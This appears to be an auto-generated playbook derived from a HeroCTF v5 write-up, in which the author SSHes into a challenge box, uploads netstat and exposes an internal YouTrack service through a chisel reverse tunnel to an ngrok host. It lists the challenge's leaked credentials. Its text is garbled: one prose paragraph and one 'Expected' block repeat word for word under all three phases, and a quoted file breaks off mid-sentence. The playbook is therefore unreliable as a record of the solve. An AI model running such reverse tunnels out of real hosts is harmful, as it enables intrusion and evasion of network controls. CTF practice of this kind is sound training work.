# IMF#0 - 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A14AE5C6F7C2D43`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/System/IMF0-1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/System/IMF0-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

368 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

368 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for IMF#0 - 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)

## Tools

curl

## Phases

### enumeration: Enumeration

In this challenge, we can SSH into user bob with password password: So, there's a "YouTrack" Project Management Tool, and we can login with credentials: dev:aff6d5527753386eaf09. Since the instance machine doesn't have netstat, I'll upload it via scp: Can confirm port 8080 is listening on all interface. Also, there's a weird 35533 port open? Anyway, to access the YouTrack application, we can use a port forwarding tool. To do so, I'll use chisel: Setup a port forwarding service, like Ngrok: Setup

Documented artifact:
bob@dev:~$ cat welcome.txt 
Hi Bob!

Welcome to our firm. I'm Dave, the tech lead here. We are going to be working together on our app.

Unfortunately, I will be on leave when you arrive. So take the first few days to get familiar with our infrastructure, and tools.

We are using YouTrack as our main issue tracker. The app runs on this machine (port 8080). We are both going to use the "dev" account at first, but I will create a separate account for you later. There is also an admin account, but that's for our boss. The credentials are: "dev:aff6d5527753386eaf09".

The development server with the codebase is offline for a few days due to a hardware failure on our hosting provider's side, but don't worry about that for now.

We also have a backup server, that is supposed to backup the main app's code (but it doesn't at the time) and also the YouTrack configuration and data.

Only I have an account to access it, but you won't need it. If you really have to see if ev

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|18:56:37(HKT)]
└> ssh bob@dyn-01.heroctf.fr -p 11386
[...]
bob@dyn-01.heroctf.fr's password: 
<REDACTED_SECRET>
bob@dev:~$
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|19:12:03(HKT)]
└> ngrok tcp 4444 
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:16442 -> localhost:4444                              
[...]
...
bob@dev:~$ /tmp/chisel client 0.tcp.ap.ngrok.io:16442 R:5001:0.0.0.0:8080&
[2] 1197
11:19:01 client: Connecting to ws://0.tcp.ap.ngrok.io:16442
11:19:03 client: Connected (Latency 270.048918ms)

### enumeration: Enumeration (command 2)

In this challenge, we can SSH into user bob with password password: So, there's a "YouTrack" Project Management Tool, and we can login with credentials: dev:aff6d5527753386eaf09. Since the instance machine doesn't have netstat, I'll upload it via scp: Can confirm port 8080 is listening on all interface. Also, there's a weird 35533 port open? Anyway, to access the YouTrack application, we can use a port forwarding tool. To do so, I'll use chisel: Setup a port forwarding service, like Ngrok: Setup

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|19:01:54(HKT)]
└> scp -P 11386 -r /usr/bin/netstat bob@dyn-01.heroctf.fr:/tmp/netstat
bob@dyn-01.heroctf.fr's password:
<REDACTED_SECRET>                                                              100%  152KB 192.1KB/s   00:00
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|18:56:37(HKT)]
└> ssh bob@dyn-01.heroctf.fr -p 11386
[...]
bob@dyn-01.heroctf.fr's password: 
<REDACTED_SECRET>
bob@dev:~$
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|19:12:03(HKT)]
└> ngrok tcp 4444 
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:16442 -> localhost:4444                              
[...]
...
bob@dev:~$ /tmp/chisel client 0.tcp.ap.ngrok.io:16442 R:5001:0.0.0.0:8080&
[2] 1197
11:19:01 client: Connecting to ws://0.tcp.ap.ngrok.io:16442
11:19:03 client: Connected (Latency 270.048918ms)

### enumeration: Enumeration (command 3)

In this challenge, we can SSH into user bob with password password: So, there's a "YouTrack" Project Management Tool, and we can login with credentials: dev:aff6d5527753386eaf09. Since the instance machine doesn't have netstat, I'll upload it via scp: Can confirm port 8080 is listening on all interface. Also, there's a weird 35533 port open? Anyway, to access the YouTrack application, we can use a port forwarding tool. To do so, I'll use chisel: Setup a port forwarding service, like Ngrok: Setup

```bash
bob@dev:~$ /tmp/netstat -tunlp
(No info could be read for "-p": geteuid()=1001 but you should be root.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:35533         0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:8080            0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 {target_ip}:45091        0.0.0.0:*               LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
udp        0      0 {target_ip}:58050        0.0.0.0:*                           -
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|18:56:37(HKT)]
└> ssh bob@dyn-01.heroctf.fr -p 11386
[...]
bob@dyn-01.heroctf.fr's password: 
<REDACTED_SECRET>
bob@dev:~$
...
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/IMF#0-#4)-[2023.05.14|19:12:03(HKT)]
└> ngrok tcp 4444 
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:16442 -> localhost:4444                              
[...]
...
bob@dev:~$ /tmp/chisel client 0.tcp.ap.ngrok.io:16442 R:5001:0.0.0.0:8080&
[2] 1197
11:19:01 client: Connecting to ws://0.tcp.ap.ngrok.io:16442
11:19:03 client: Connected (Latency 270.048918ms)

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/System/IMF0-1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/System/IMF0-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
